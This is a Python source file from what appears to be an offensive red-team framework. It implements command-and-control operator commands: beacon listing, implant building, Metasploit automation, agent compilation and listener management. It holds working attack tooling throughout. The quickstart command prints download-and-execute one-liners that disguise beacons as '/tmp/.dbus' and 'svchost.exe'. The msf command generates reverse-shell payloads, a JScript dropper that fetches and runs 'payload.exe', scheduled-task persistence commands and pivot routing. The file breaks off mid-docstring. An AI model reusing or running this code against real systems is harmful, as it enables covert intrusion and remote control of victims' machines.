"""Command & Control command set.

Phase-scoped home for the C2 / beacon operator commands (category
``10. Command & Control``). This module is intentionally an empty, active
``CommandSet`` scaffold: migrate one ``do_*`` method at a time out of
``lazyown.py`` into this class.

Migration rule
--------------
When you paste a ``do_<name>`` method here you MUST delete the original copy
from ``lazyown.py`` in the same change. Registering the same command name on
both the shell and an active ``CommandSet`` raises a duplicate-command error
at startup. Decorate migrated methods with
``@cmd2.with_category(command_and_control_category)`` so they keep their help
grouping, and rely on :class:`cli.commands._base.LazyOwnCommandSet` to forward
``self.params`` / ``self.cmd`` / other shell state once registered.

Discovery is automatic: :func:`cli.registry.register_command_sets` finds this
class at startup, so no wiring change is needed as commands are added.
"""

from __future__ import annotations

import base64
import glob
import json
import os
import shlex
import subprocess
import tempfile
import time

import cmd2
import yaml

import utils as _lazy_utils
from cli.aliases import load_aliases as _load_aliases
from cli.assign import apply_assign as _apply_assign
from cli.commands._base import LazyOwnCommandSet
from core.config import save_payload as _save_payload
from utils import (
    CYAN,
    GREEN,
    RED,
    RESET,
    YELLOW,
    Filter,
    MemoryStore,
    check_lhost,
    check_lport,
    check_rhost,
    command_and_control_category,
    copy2clip,
    create_caldera_config,
    is_binary_present,
    is_exist,
    print_error,
    print_msg,
    print_succ,
    print_warn,
    run_command,
)


class CommandAndControlCommandSet(LazyOwnCommandSet):
    """Command & Control phase commands (migrate ``do_*`` here one at a time)."""

    phase = "c2"
    category = command_and_control_category

    @cmd2.with_category(command_and_control_category)
    def do_c2_status(self, _line):
        """Show consolidated C2 status: listeners, beacons, implants, and sessions."""
        sessions_dir = self.params.get("sessions_dir") or os.path.join(
            os.path.dirname(os.path.dirname(os.path.dirname(os.path.abspath(__file__)))),
            "sessions",
        )
        c2_host = self.params.get("lhost", "127.0.0.1")
        c2_port = self.params.get("c2_port", 4444)
        c2_user = self.params.get("c2_user", "?")
        c2_route = self.params.get("c2_malleable_route", "/")

        print_msg(f"{'=' * 60}")
        print_msg("  C2 STATUS")
        print_msg(f"{'=' * 60}")
        print_msg(f"  Endpoint    : https://{c2_host}:{c2_port}")
        print_msg(f"  Route       : {c2_route}")
        print_msg(f"  Operator    : {c2_user}")

        beacons = []
        logs = 0
        configs = 0
        if os.path.isdir(sessions_dir):
            for entry in os.listdir(sessions_dir):
                if entry.endswith(".log") and not entry.startswith("LazyOwn_session"):
                    logs += 1
                    client_id = entry[:-4]
                    log_path = os.path.join(sessions_dir, entry)
                    try:
                        mtime = os.path.getmtime(log_path)
                        age = int(time.time() - mtime)
                        status = f"{GREEN}ACTIVE{RESET}" if age < 120 else f"{YELLOW}IDLE{RESET}"
                    except OSError:
                        age = -1
                        status = "unknown"
                    beacons.append((client_id, age, status))
                if entry.startswith("implant_config_") and entry.endswith(".json"):
                    configs += 1

        print_msg(f"  Beacons     : {len(beacons)} ({logs} logs, {configs} configs)")
        if beacons:
            print_msg(f"  {'Client ID':<30} {'Age(s)':>8}  Status")
            print_msg(f"  {'-' * 30} {'-' * 8}  {'-' * 12}")
            for client_id, age, status in sorted(beacons, key=lambda x: x[1]):
                print_msg(f"  {client_id:<30} {age:>8}  {status}")

        key_path = os.path.join(sessions_dir, "key.aes")
        if os.path.exists(key_path):
            print_succ(f"  AES Key     : sessions/key.aes ({os.path.getsize(key_path)} bytes)")

        implant_dir = os.path.join(sessions_dir, "implant")
        if os.path.isdir(implant_dir):
            implants = [f for f in os.listdir(implant_dir) if not f.startswith(".")]
            print_msg(f"  Implants    : {len(implants)} in sessions/implant/")

        print_msg(f"{'=' * 60}")

    @cmd2.with_category(command_and_control_category)
    def do_c2_beacons(self, _line):
        """List all active beacon sessions with their last-seen timestamps."""
        sessions_dir = self.params.get("sessions_dir") or os.path.join(
            os.path.dirname(os.path.dirname(os.path.dirname(os.path.abspath(__file__)))),
            "sessions",
        )
        found = False
        if not os.path.isdir(sessions_dir):
            print_warn("No sessions directory found.")
            return
        for entry in sorted(os.listdir(sessions_dir)):
            if not entry.endswith(".log") or entry.startswith("LazyOwn_session"):
                continue
            found = True
            client_id = entry[:-4]
            log_path = os.path.join(sessions_dir, entry)
            try:
                mtime = os.path.getmtime(log_path)
                age = int(time.time() - mtime)
                age_str = f"{age}s ago" if age < 3600 else f"{age // 3600}h ago"
            except OSError:
                age_str = "unknown"
            config_path = os.path.join(sessions_dir, f"implant_config_{client_id}.json")
            rhost = ""
            if os.path.exists(config_path):
                try:
                    with open(config_path) as f:
                        cfg = json.load(f)
                    rhost = cfg.get("rhost", "")
                except (json.JSONDecodeError, OSError):
                    pass
            print_msg(f"  {client_id:<30} {age_str:<12} rhost={rhost or '?'}")
        if not found:
            print_warn("No beacon sessions found.")

    @cmd2.with_category(command_and_control_category)
    def do_c2_keygen(self, _line):
        """Generate a fresh AES-256 key for beacon encryption."""
        import os as _os

        sessions_dir = self.params.get("sessions_dir") or os.path.join(
            os.path.dirname(os.path.dirname(os.path.dirname(os.path.abspath(__file__)))),
            "sessions",
        )
        _os.makedirs(sessions_dir, exist_ok=True)
        key_path = os.path.join(sessions_dir, "key.aes")
        new_key = _os.urandom(32)
        with open(key_path, "wb") as f:
            f.write(new_key)
        print_succ(f"AES-256 key generated: {key_path} ({len(new_key)} bytes)")
        print_msg(f"  Hex: {new_key.hex()}")

    @cmd2.with_category(command_and_control_category)
    def do_c2_quickstart(self, _line):
        """Quick C2 setup: generate key, prepare implant dir, print beacon commands.

        One-shot setup that prepares everything needed for a C2 session:
        AES key, implant staging directory, and ready-to-use beacon commands
        for both Linux and Windows targets.
        """
        import os as _os

        sessions_dir = self.params.get("sessions_dir") or os.path.join(
            os.path.dirname(os.path.dirname(os.path.dirname(os.path.abspath(__file__)))),
            "sessions",
        )
        _os.makedirs(sessions_dir, exist_ok=True)
        _os.makedirs(os.path.join(sessions_dir, "implant"), exist_ok=True)

        key_path = os.path.join(sessions_dir, "key.aes")
        if not os.path.exists(key_path):
            new_key = _os.urandom(32)
            with open(key_path, "wb") as f:
                f.write(new_key)
            print_succ(f"AES-256 key generated: {key_path}")

        lhost = self.params.get("lhost", "127.0.0.1")
        c2_port = self.params.get("c2_port", 4444)
        route = self.params.get("c2_malleable_route", "/")
        aes_key = self.params.get("aes_key", "")

        print_msg(f"\n{'=' * 60}")
        print_msg("  C2 QUICKSTART")
        print_msg(f"{'=' * 60}")
        print_msg(f"  Listener    : https://{lhost}:{c2_port}")
        print_msg(f"  Route       : {route}")
        print_msg("  Implants    : sessions/implant/")
        print_msg(f"{'=' * 60}")

        print_msg(f"\n{GREEN}[+] Linux beacon one-liner:{RESET}")
        print_msg(
            f"  curl -sk 'https://{lhost}:{c2_port}{route}lin' -o /tmp/.dbus && chmod +x /tmp/.dbus && /tmp/.dbus"
        )

        print_msg(f"\n{GREEN}[+] Windows beacon (PowerShell):{RESET}")
        print_msg(
            f"  iwr -Uri 'https://{lhost}:{c2_port}{route}win.exe' -OutFile $env:TEMP\\svchost.exe; Start-Process $env:TEMP\\svchost.exe"
        )

    @cmd2.with_category(command_and_control_category)
    def do_c2_beacon_cmd(self, line):
        """Queue a command for execution on a connected beacon.

        Usage:
            c2_beacon_cmd <client_id> <command>
            c2_beacon_cmd abc123 id
        """
        parts = line.strip().split(maxsplit=1)
        if len(parts) < 2:
            print_error("Usage: c2_beacon_cmd <client_id> <command>")
            return

        client_id, command = parts
        sessions_dir = self.params.get("sessions_dir") or os.path.join(
            os.path.dirname(os.path.dirname(os.path.dirname(os.path.abspath(__file__)))),
            "sessions",
        )

        cmd_queue = os.path.join(sessions_dir, f"cmd_{client_id}.json")
        cmds: list[str] = []
        if os.path.exists(cmd_queue):
            try:
                with open(cmd_queue) as f:
                    cmds = json.load(f)
            except (json.JSONDecodeError, OSError):
                cmds = []

        cmds.append(command)
        with open(cmd_queue, "w") as f:
            json.dump(cmds, f)

        print_succ(f"Command queued for {client_id}: {command}")
        print_msg(f"  Command queue: sessions/cmd_{client_id}.json ({len(cmds)} pending)")

    @cmd2.with_category(command_and_control_category)
    def do_c2_implant(self, line):
        """Generate a compiled implant payload for the target platform.

        Usage:
            c2_implant <linux|windows> [output_name]
            c2_implant linux mybeacon
        """
        parts = line.strip().split()
        platform = parts[0] if parts else ""
        name = parts[1] if len(parts) > 1 else "implant"

        lhost = self.params.get("lhost", "127.0.0.1")
        c2_port = self.params.get("c2_port", 4444)
        route = self.params.get("c2_malleable_route", "/")
        aes_key_hex = self.params.get("aes_key", "")

        sessions_dir = self.params.get("sessions_dir") or os.path.join(
            os.path.dirname(os.path.dirname(os.path.dirname(os.path.abspath(__file__)))),
            "sessions",
        )
        implant_dir = os.path.join(sessions_dir, "implant")
        os.makedirs(implant_dir, exist_ok=True)

        if platform == "linux":
            print_msg("Generating Linux Go implant...")
            print_msg(f"  Target: https://{lhost}:{c2_port}{route}")
            print_msg("  For compile instructions, use: c2_builder")
        elif platform == "windows":
            print_msg("Generating Windows implant...")
            print_msg(f"  Target: https://{lhost}:{c2_port}{route}")
            print_msg("  For compile instructions, use: c2_builder")
        else:
            print_error("Platform must be 'linux' or 'windows'")
            print_msg("Usage: c2_implant <linux|windows> [output_name]")
            return

        self.onecmd("c2_builder")


__all__ = ["CommandAndControlCommandSet"]
WINDOWS_PLATFORM = "windows"


def select_agent_flavour(run_tests: list[str], platform: str) -> str:
    """Pick the agent script extension from the tests of the current run.

    Args:
        run_tests: Test scripts generated during this run.
        platform: Normalised plan platform ("" when the plan declares none).

    Returns:
        ".ps1" or ".sh".
    """
    sh_scripts = [p for p in run_tests if p.endswith(".sh")]
    ps_scripts = [p for p in run_tests if p.endswith(".ps1")]
    if platform == WINDOWS_PLATFORM:
        return ".ps1"
    if platform:
        return ".sh"
    if sh_scripts and not ps_scripts:
        return ".sh"
    if ps_scripts and not sh_scripts:
        return ".ps1"
    return ".sh" if len(sh_scripts) >= len(ps_scripts) else ".ps1"


for _lazy_name in dir(_lazy_utils):
    if not _lazy_name.startswith("_"):
        globals().setdefault(_lazy_name, getattr(_lazy_utils, _lazy_name))


del _lazy_utils, _lazy_name


class CommandAndControlMigratedCommandSet(LazyOwnCommandSet):
    phase = "command_and_control"
    category = "10. Command & Control"

    @cmd2.with_category("10. Command & Control")
    def do_msf(self, line):
        """
        Automates various Metasploit tasks including scanning for vulnerabilities, setting up reverse shells, and creating payloads.

        1. If no arguments are provided:
            - Retrieves the target IP (`self.params['rhost']`) from parameters.
            - Checks if the IP is valid using `check_rhost()`. If invalid, exits the function.
            - Creates a Metasploit resource script (`/tmp/scan_vulnerabilities.rc`) that includes commands for scanning ports, enumerating services, and checking for known vulnerabilities.
            - Executes Metasploit with the created resource script and then deletes the temporary file.
            - Prints a shutdown message after running the scan.

        2. If the argument starts with "rev":
            - Sets up a reverse shell payload based on the specified platform and user choice (with or without meterpreter).
            - Creates a Metasploit resource script (`/tmp/handler.rc`) for handling incoming reverse shell connections.
            - Executes Metasploit with the created resource script and then deletes the temporary file.
            - Prints a shutdown message after setting up the handler.

        3. If the argument starts with "lnk":
            - Configures parameters (`self.params['lhost']`, `lport`) for creating a payload.
            - Uses `msfvenom` to generate a payload executable and saves it in the `sessions` directory.
            - Creates an XML file (`download_payload.xml`) that will be used to download and execute the payload on a target machine.
            - Creates a PowerShell script (`create_lnk.ps1`) to generate a shortcut file (`.lnk`) pointing to the payload.
            - Prints instructions and generates a command to copy to the clipboard for setting up the payload and files.

        4. If the argument starts with "autoroute":
            - Configures parameters for setting up a Metasploit session and autorouting.
            - Creates a Metasploit resource script (`/tmp/autoroute.rc`) to handle exploit sessions and assign up autorouting.
            - Executes Metasploit with the resource script and starts a SOCKS proxy for routing traffic.
            - Configures proxychains to use the Metasploit SOCKS proxy and prints instructions for using proxychains with tools.

        :param line: The command line input that determines which Metasploit task to automate.
        :type line: str
        :returns: None

        Manual execution:
        To manually run these tasks, you would need to:
        - For scanning: Create and run the resource script using `msfconsole -r /tmp/scan_vulnerabilities.rc`.
        - For reverse shells: Configure and run the resource script with the appropriate payload settings.
        - For payload generation and shortcuts: Use `msfvenom` and create XML and PowerShell scripts as specified.
        - For autorouting: Create and run the resource script for autorouting and configure proxychains.

        Note: Ensure all required parameters (`self.params['lhost']`, `lport`, etc.) are assign before running these tasks.
        """

        if not line:
            rhost = self.params["rhost"]
            if not check_rhost(self.params["rhost"]):
                return
            TARGET_IP = self.params["rhost"]
            rc_file_path = "/tmp/scan_vulnerabilities.rc"

            with open(rc_file_path, "w") as file:
                file.write(f"""
            # Configurar la IP del objetivo
            setg RHOSTS {TARGET_IP}

            # Escanear puertos abiertos
            use auxiliary/scanner/portscan/tcp
            set THREADS 10
            run

            # Enumerar servicios y versiones
            use auxiliary/scanner/portscan/tcp
            set PORTS 1-65535
            run

            # Buscar vulnerabilidades conocidas
            use auxiliary/scanner/vuln/ms17_010_eternalblue
            set RHOSTS {TARGET_IP}
            run

            # Probar exploits y enumerar vulnerabilidades
            use auxiliary/scanner/ftp/anonymous
            set RHOSTS {TARGET_IP}
            run

            # Search vulnerability exploitation modules
            search ms17_010

            # Terminate session
            exit
            """)

            subprocess.run(["msfconsole", "-r", rc_file_path], check=True)

            if os.path.exists(rc_file_path):
                os.remove(rc_file_path)

            print_msg(f"{YELLOW}Shutdown msfconsole scan {RED} [;,;] {RESET}")
            return
        elif line.startswith("rev"):
            """Automate msfconsole exploit setup"""
            args = line.split(" ")

            if len(args) == 1:
                setpayload = "windows/meterpreter/reverse_tcp"
            elif len(args) == 2:
                if args[1] in ["win", "win64", "lin", "lin64", "mac", "mac64", "android"]:
                    print_msg("Select payload type:")
                    print_msg("1: With meterpreter")
                    print_msg("2: Without meterpreter")
                    choice = input("Enter your choice (1 or 2): ").strip()

                    if args[1] == "win":
                        if choice == "1":
                            setpayload = "windows/meterpreter/reverse_tcp"
                        elif choice == "2":
                            setpayload = "windows/shell_reverse_tcp"
                        else:
                            print_error("Invalid choice")
                            return
                    elif args[1] == "win64":
                        if choice == "1":
                            setpayload = "windows/x64/meterpreter/reverse_tcp"
                        elif choice == "2":
                            setpayload = "windows/x64/shell_reverse_tcp"
                        else:
                            print_error("Invalid choice")
                            return
                    elif args[1] == "lin":
                        if choice == "1":
                            setpayload = "linux/x86/meterpreter/reverse_tcp"
                        elif choice == "2":
                            setpayload = "linux/x86/shell_reverse_tcp"
                        else:
                            print_error("Invalid choice")
                            return
                    elif args[1] == "lin64":
                        if choice == "1":
                            setpayload = "linux/x64/meterpreter/reverse_tcp"
                        elif choice == "2":
                            setpayload = "linux/x64/shell_reverse_tcp"
                        else:
                            print_error("Invalid choice")
                            return
                    elif args[1] == "mac":
                        if choice == "1":
                            setpayload = "osx/x86/meterpreter/reverse_tcp"
                        elif choice == "2":
                            setpayload = "osx/x86/shell_reverse_tcp"
                        else:
                            print_error("Invalid choice")
                            return
                    elif args[1] == "mac64":
                        if choice == "1":
                            setpayload = "osx/x64/meterpreter/reverse_tcp"
                        elif choice == "2":
                            setpayload = "osx/x64/shell_reverse_tcp"
                        else:
                            print_error("Invalid choice")
                            return
                    elif args[1] == "android":
                        if choice == "1":
                            setpayload = "android/meterpreter/reverse_tcp"
                        elif choice == "2":
                            setpayload = "android/shell_reverse_tcp"
                        else:
                            print_error("Invalid choice")
                            return
                    print_msg(f"Selected payload: {setpayload}")

                else:
                    print_error("Invalid platform specified")

            lhost = self.params["lhost"]
            lport = self.params["lport"]
            if not self.params["lhost"] or not lport:
                print_error(f"self.params['lhost'] or lport must be assign use assign lhost <ip>{RESET}")
                return
            lhost = f"{self.params['lhost']}"
            lport = f"{lport}"

            rc_file_path = "/tmp/handler.rc"

            with open(rc_file_path, "w") as file:
                file.write(f"""
                use exploit/multi/handler
                set payload {setpayload}
                set LHOST {self.params["lhost"]}
                set LPORT {lport}
                run
                """)

            subprocess.run(["msfconsole", "-r", rc_file_path], check=True)
            if os.path.exists(rc_file_path):
                os.remove(rc_file_path)
            print_msg(f"{YELLOW}Shutdown rev meterpreter sessions {RED} [;,;] {RESET}")
            return

        elif line.startswith("lnk"):
            lhost = self.params["lhost"]
            lport = self.params["lport"]
            if not self.params["lhost"] or not lport:
                print_error(f"self.params['lhost'] or lport must be assign use assign lhost <ip>{RESET}")
                return

            lhost = f"{self.params['lhost']}"
            lport = f"{lport}"

            web_root = "sessions"
            payload = "C:\\xampp\\htdocs\\payload.exe"
            args = line.split(" ")
            if not self.params["lhost"] or not lport:
                print_error("self.params['lhost'] o lport deben estar establecidos. Usa 'assign lhost <ip>'")
            else:
                setpayload = "windows/meterpreter/reverse_tcp"
                if len(args) == 1:
                    setpayload = "windows/meterpreter/reverse_tcp"
                elif len(args) == 2:
                    if args[1] == "win":
                        setpayload = "windows/meterpreter/reverse_tcp"
                    if args[1] == "win64":
                        setpayload = "windows/x64/meterpreter/reverse_tcp"

                payload_path = os.path.join(web_root, "payload.exe")
                if setpayload not in (
                    "windows/meterpreter/reverse_tcp",
                    "windows/x64/meterpreter/reverse_tcp",
                ):
                    print_error(f"Unsupported payload: {setpayload}")
                    return
                if not check_lhost(self.params["lhost"]):
                    return
                subprocess.run(
                    [
                        "msfvenom",
                        "-p",
                        setpayload,
                        f"LHOST={self.params['lhost']}",
                        f"LPORT={lport}",
                        "-f",
                        "exe",
                        "-o",
                        payload_path,
                    ],
                    shell=False,
                    check=True,
                )
                print_msg("Payload created successfully at: " + payload_path)

                xml_content = f"""<?xml version="1.0"?>
                <job>
                <script language="JScript">
                    var objShell = new ActiveXObject("WScript.Shell");
                    var objExec = objShell.Exec("cmd.exe /c powershell -Command \\"Invoke-WebRequest -Uri 'http://{self.params["lhost"]}/payload.exe' -OutFile 'C:\\Windows\\Temp\\payload.exe'; Start-Process 'C:\\Windows\\Temp\\payload.exe'\\"");
                </script>
                </job>
                """
                xml_path = os.path.join(web_root, "download_payload.xml")
                with open(xml_path, "w") as xml_file:
                    xml_file.write(xml_content)
                print_msg("XML file created successfully at " + xml_path)
                print_msg(f"Make sure the payload is at: {payload}")
                ps_script_content = f"""
                $WshShell = New-Object -ComObject WScript.Shell
                $Shortcut = $WshShell.CreateShortcut("c:\\Common Applications\\Calculator.lnk")
                $Shortcut.TargetPath = "{payload}"
                $Shortcut.Save()
                """.replace("                ", "")
                ps_script_path = os.path.join("sessions", "create_lnk.ps1")
                with open(ps_script_path, "w") as ps_script_file:
                    ps_script_file.write(ps_script_content)

                print_msg(f"Script de PowerShell creado en {ps_script_path}")
                print_msg("Run this script on the Windows machine to create the .lnk file:")
                print(ps_script_content)

                cmd = f"""echo 'powershell -Command \\"Invoke-WebRequest -Uri \'http://{self.params["lhost"]}/create_lnk.ps1\' -OutFile \'C:\\Windows\\Temp\\create_lnk.ps1\'; schtasks /create /tn \'DownloadPayload\' /ps1 \'C:\\Windows\\Temp\\create_lnk.ps1\' /f; schtasks /run /tn \'DownloadPayload\' ; powershell -ExecutionPolicy Bypass -File create_lnk.ps1' | xclip -sel clip"""
                print_msg(
                    f"El payload y los archivos necesarios han sido generados exitosamente. el comando {cmd} se copio en la clipboard, ejecute www para diponer los archivos mediante un servidor web"
                )
                self.cmd(cmd)
                return

        elif line.startswith("autoroute"):
            args = line.split(" ")
            lhost = self.params["lhost"]
            lport = self.params["lport"]
            if not self.params["lhost"] or not lport:
                print_error(f"self.params['lhost'] or lport must be assign use assign lhost <ip>{RESET}")
                return
            if len(args) == 1:
                setpayload = "windows/meterpreter/reverse_tcp"
            elif len(args) == 2:
                if args[1] == "win":
                    setpayload = "windows/meterpreter/reverse_tcp"
                if args[1] == "win64":
                    setpayload = "windows/x64/meterpreter/reverse_tcp"
                elif args[1] == "lin":
                    setpayload = "linux/x86/meterpreter/reverse_tcp"
                elif args[1] == "lin64":
                    setpayload = "linux/x64/meterpreter/reverse_tcp"
                elif args[1] == "mac":
                    setpayload = "osx/x86/shell_reverse_tcp"
                elif args[1] == "mac64":
                    setpayload = "osx/x64/meterpreter/reverse_tcp"

            session_id = "1"
            target_subnet = "192.168.100.0"
            netmask = "255.255.255.0"
            rc_file_path = "/tmp/autoroute.rc"

            with open(rc_file_path, "w") as file:
                file.write(f"""
            use exploit/multi/handler
            set payload {setpayload}
            set LHOST {self.params["lhost"]}
            set LPORT {lport}
            exploit -j -z

            # After getting a session
            sessions -i {session_id}
            run post/multi/manage/autoroute RHOST={target_subnet} NETMASK={netmask}

            # Exit the Metasploit console
            exit
            """)
            subprocess.run(["msfconsole", "-r", rc_file_path], check=True)
            subprocess.run(
                [
                    "msfconsole",
                    "-q",
                    "-x",
                    "use auxiliary/server/socks_proxy; set SRVHOST 127.0.0.1; set SRVPORT 1080; run -j",
                ],
                check=True,
            )
            # proxychains_conf_path = '/etc/proxychains.conf'
            # with open(proxychains_conf_path, 'a') as file:
            #    file.write("\nsocks4 127.0.0.1 1080")
            print_msg("Proxychains is configured to use the Metasploit SOCKS proxy on 127.0.0.1:1080")
            print_msg("You can now use proxychains with your tools, e.g., proxychains nmap -sT -Pn <target_ip>")

            # Cleanup
            if os.path.exists(rc_file_path):
                os.remove(rc_file_path)

    @cmd2.with_category("10. Command & Control")
    def do_c2(self, line):
        """Handle C2 server setup and agent compilation.

        This method manages the process of setting up a Command and Control (C2)
        server and compiling a corresponding agent for various platforms.

        Args:
            line (str): Specifies the victim ID and optional C2 server configurations.
                - Victim ID: The identifier for the target agent.
                - Tunnel Option (optional): Append '1' to use a Cloudflare tunnel.
                - Target Choice (optional): A number from '1' to '7' to specify the
                agent platform (default is '1' for Windows PowerShell).
                    - '1': Windows PowerShell
                    - '2': Linux Shell
                    - '3': Windows Batch
                    - '4': macOS Shell
                    - '5': Android Shell
                    - '6': iOS Shell
                    - '7': WebAssembly Shell
                - Tunnel Toggle (optional): After the victim ID and target choice,
                you can append '1' to enable the Cloudflare tunnel or '0' to disable it.

        Returns:
            None

        Raises:
            None

        Example Usage:
            c2 victim-1  # Compiles a Windows PowerShell agent
            c2 victim-2 2 # Compiles a Linux Shell agent
            c2 victim-3 1 1 # Compiles a Windows PowerShell agent with Cloudflare tunnel

        Notes:
            - Ensure the 'self.params['lhost']' and 'self.params['c2_port']' parameters are correctly set in the
            `payload.json` config file before calling this method.
            - The `modules/run` file and files in `modules/backdoor/` and
            `modules/rootkit/` directories must exist for the agent compilation
            process.
            - The go artifactory is ofuscated by garble if is installed
        """
        from modules.c2_builder import C2Builder

        use_tunnel = False
        choice = None
        if line and line.strip():
            args = line.split()
            args = line.split()
            num_args = len(args)
            if num_args >= 1:
                line = args[0]
                if num_args == 2:
                    potential_choice = args[1]
                    if potential_choice in ["1", "2", "3", "4", "5", "6", "7"]:
                        choice = potential_choice
                    elif potential_choice == "1":
                        use_tunnel = True
                    elif potential_choice == "0":
                        use_tunnel = False
                    else:
                        print_error("Invalid option. Use '1' for tunnel, or target choice [1-7].")
                        return
                elif num_args == 3:
                    line = args[0]
                    choice = args[1]
                    if args[2] == "1":
                        use_tunnel = True
                    elif args[2] == "0":
                        use_tunnel = False
                    else:
                        print_error("Invalid tunnel option. Use '1' or '0'.")
                        return
            else:
                print_error(
                    "You need to specify the victim-id, for example: c2 victim-1. [1 win ps1 | 2 linux | 3 win bat] "
                )
                return
        else:
            try:
                line = input(f"    {CYAN}[?] victim-id (e.g. victim-1): {RESET}").strip()
            except (EOFError, KeyboardInterrupt):
                print_warn("c2 cancelled.")
                return
            if not line:
                print_error(
                    "You need to specify the victim-id, for example: c2 victim-1. [1 win ps1 | 2 linux | 3 win bat] "
                )
                return

        from modules.c2_credentials import resolve_credentials

        c2_user, c2_pass = resolve_credentials(self.params)
        builder = C2Builder(
            params=self.params,
            sessions_dir=self.sessions_dir,
            cmd_fn=self.cmd,
            onecmd_fn=self.onecmd,
            toastr_fn=self.display_toastr,
            c2_user=c2_user,
            c2_pass=c2_pass,
        )
        result = builder.run(line, choice, use_tunnel)
        if not result:
            return

        self.c2_url = result["c2_url"]
        self.c2_clientid = result["c2_clientid"]
        self.c2_auth = result["c2_auth"]
        lport = result["lport"]
        platform = result["platform"]
        result["binary"]
        server = result["server_cmd"]

        if result["port_in_use"]:
            command = "cp modules/backdoor/*.h sessions && cd sessions && x86_64-w64-mingw32-gcc -o b.exe b.c -lwininet -lwsock32 && gcc -o server server.c && cd .."
            self.cmd(command)
            print_msg(f"Agent {line}/{platform} Crafted.")
        else:
            choice = input(f"    {CYAN}[?] start C2 Server ? (yes/no): ") or "yes"
            if choice == "yes":
                command = "cp modules/backdoor/*.h sessions && cd sessions && x86_64-w64-mingw32-gcc -o b.exe b.c -lwininet -lwsock32 && gcc -o server server.c && cd .."
                self.cmd(command)
                print_msg("Credentials stored in sessions/credentials_c2.txt")
                self.cmd(server)
                print_warn(f"Shutdown Server C&C at port:{RED} {lport}")

        return

    @cmd2.with_category("10. Command & Control")
    def do_listener(self, line):
        """Manage C2 listeners: list, add, start, stop, remove.

        Usage:
            listener list                  - Show all configured listeners
            listener add <port> [ssl]      - Add a new listener (ssl: true/false)
            listener start <id>            - Start a listener via C2 API
            listener stop <id>             - Stop a listener via C2 API
            listener remove <id>           - Remove a listener

        Examples:
            listener add 4445 true
            listener start listener-4445
            listener stop default
        """
        import requests

        from modules.listener_manager import ListenerManager

        parts = line.strip().split()
        if not parts:
            print_error("Usage: listener <list|add|start|stop|remove> [...]")
            return

        action = parts[0].lower()
        mgr = ListenerManager(app=None, sessions_dir=self.sessions_dir)

        def _api(method, endpoint, payload=None):
            try:
                url = f"{self.c2_url}/api/{endpoint}"
                auth = self.c2_auth
                headers = {}
                cached = os.path.join(
                    os.path.dirname(os.path.dirname(os.path.dirname(os.path.abspath(__file__)))),
                    "sessions",
                    ".c2_token",
                )
                try:
                    with open(cached, encoding="utf-8") as fh:
                        bearer = str(json.load(fh).get("token", "") or "")
                except (OSError, ValueError):
                    bearer = ""
                if bearer:
                    headers["X-LazyOwn-Token"] = bearer
                if method == "GET":
                    r = requests.get(url, auth=auth, headers=headers, timeout=3)
                elif method == "POST":
                    r = requests.post(url, json=payload, auth=auth, headers=headers, timeout=3)
                elif method == "DELETE":
                    r = requests.delete(url, auth=auth, headers=headers, timeout=3)
                else:
                    return None
                return r.json() if r.status_code < 400 else None
            except Exception:
                return None

        if action == "list":
            entries = mgr.status()
            if not entries:
                print_warn("No listeners configured.")
                return
            api_status = _api("GET", "listeners")
            runtime_map: dict = {}
            if api_status and "listeners" in api_status:
                runtime_map = {s["id"]: s.get("running", False) for s in api_status["listeners"]}
            print_msg(f"{'ID':<20} {'Port':<8} {'SSL':<6} {'Active':<8} {'Running'}")
            print_msg("-" * 55)
            for entry in entries:
                lid = entry.get("id", "-")
                running = str(runtime_map.get(lid, entry.get("running", "?")))
                print_msg(
                    f"{lid:<20} {entry.get('port', '-'):<8} "
                    f"{str(entry.get('ssl', False)):<6} "
                    f"{str(entry.get('active', True)):<8} {running}"
                )

        elif action == "add":
            if len(parts) < 2:
                print_error("Usage: listener add <port> [ssl]")
                return
            try:
                port = int(parts[1])
            except ValueError:
                print_error("Port must be an integer.")
                return
            ssl_flag = parts[2].lower() in ("true", "yes", "1") if len(parts) > 2 else False
            for entry in mgr.status():
                if entry.get("port") == port:
                    print_warn(f"A listener on port {port} already exists ({entry.get('id')}).")
                    return
            listener = mgr.add(port=port, ssl=ssl_flag)
            api_result = _api(
                "POST",
                "listeners",
                {
                    "id": listener.id,
                    "port": port,
                    "ssl": ssl_flag,
                    "start": True,
                },
            )
            if api_result and api_result.get("status") == "ok":
                print_succ(f"Listener {listener.id} added and started on port {port}.")
            else:
                print_msg(f"Listener {listener.id} added to config. Start lazyc2 to activate.")

        elif action == "start":
            if len(parts) < 2:
                print_error("Usage: listener start <id>")
                return
            listener_id = parts[1]
            api_result = _api("POST", f"listeners/{listener_id}/start")
            if api_result and api_result.get("status") == "ok":
                print_succ(f"Listener {listener_id} started.")
            else:
                print_warn(f"Could not start {listener_id} via API. Restart lazyc2 to apply changes.")

        elif action == "stop":
            if len(parts) < 2:
                print_error("Usage: listener stop <id>")
                return
            listener_id = parts[1]
            api_result = _api("POST", f"listeners/{listener_id}/stop")
            if api_result and api_result.get("status") == "ok":
                print_succ(f"Listener {listener_id} stopped.")
            else:
                print_warn(f"Could not stop {listener_id} via API.")

        elif action == "remove":
            if len(parts) < 2:
                print_error("Usage: listener remove <id>")
                return
            listener_id = parts[1]
            if not mgr.remove(listener_id):
                return
            api_result = _api("DELETE", f"listeners/{listener_id}")
            if api_result and api_result.get("status") == "ok":
                print_succ(f"Listener {listener_id} removed.")
            else:
                print_msg(f"Listener {listener_id} removed from config.")

        else:
            print_error(f"Unknown action: {action}. Use list, add, start, stop, remove.")

    @cmd2.with_category("10. Command & Control")
    def do_sandbox(self, line):
        """Toggle or query Docker sandbox mode.

        When ``sandboxed`` is ``true`` in ``payload.json``, the framework
        automatically runs inside a Docker container on the next launch.

        Usage:
            sandbox         - Show current sandbox status
            sandbox on      - Enable sandbox mode
            sandbox off     - Disable sandbox mode
        """
        action = line.strip().lower() if line else ""

        if not action:
            current = self.params.get("sandboxed", False)
            status = "ENABLED" if current else "DISABLED"
            print_msg(f"Sandbox mode is currently: {status}")
            print_msg("Usage: sandbox [on|off]")
            return

        if action in ("on", "true", "1", "yes"):
            new_val = True
        elif action in ("off", "false", "0", "no"):
            new_val = False
        else:
            print_error("Usage: sandbox [on|off]")
            return

        updated = _apply_assign(self.params, "sandboxed", new_val, save=_save_payload)
        if not updated:
            print_error("'sandboxed' key not found in payload.json. Run 'show' to inspect config.")
            return

        try:
            self.aliases.update(_load_aliases(self.params))
        except Exception as exc:
            print_warn(f"aliases refresh failed after sandbox toggle: {exc}")

        new_status = "ENABLED" if new_val else "DISABLED"
        print_succ(f"Sandbox mode {new_status}. Restart LazyOwn to apply.")

    @cmd2.with_category("10. Command & Control")
    def do_msfrpc(self, line):
        """
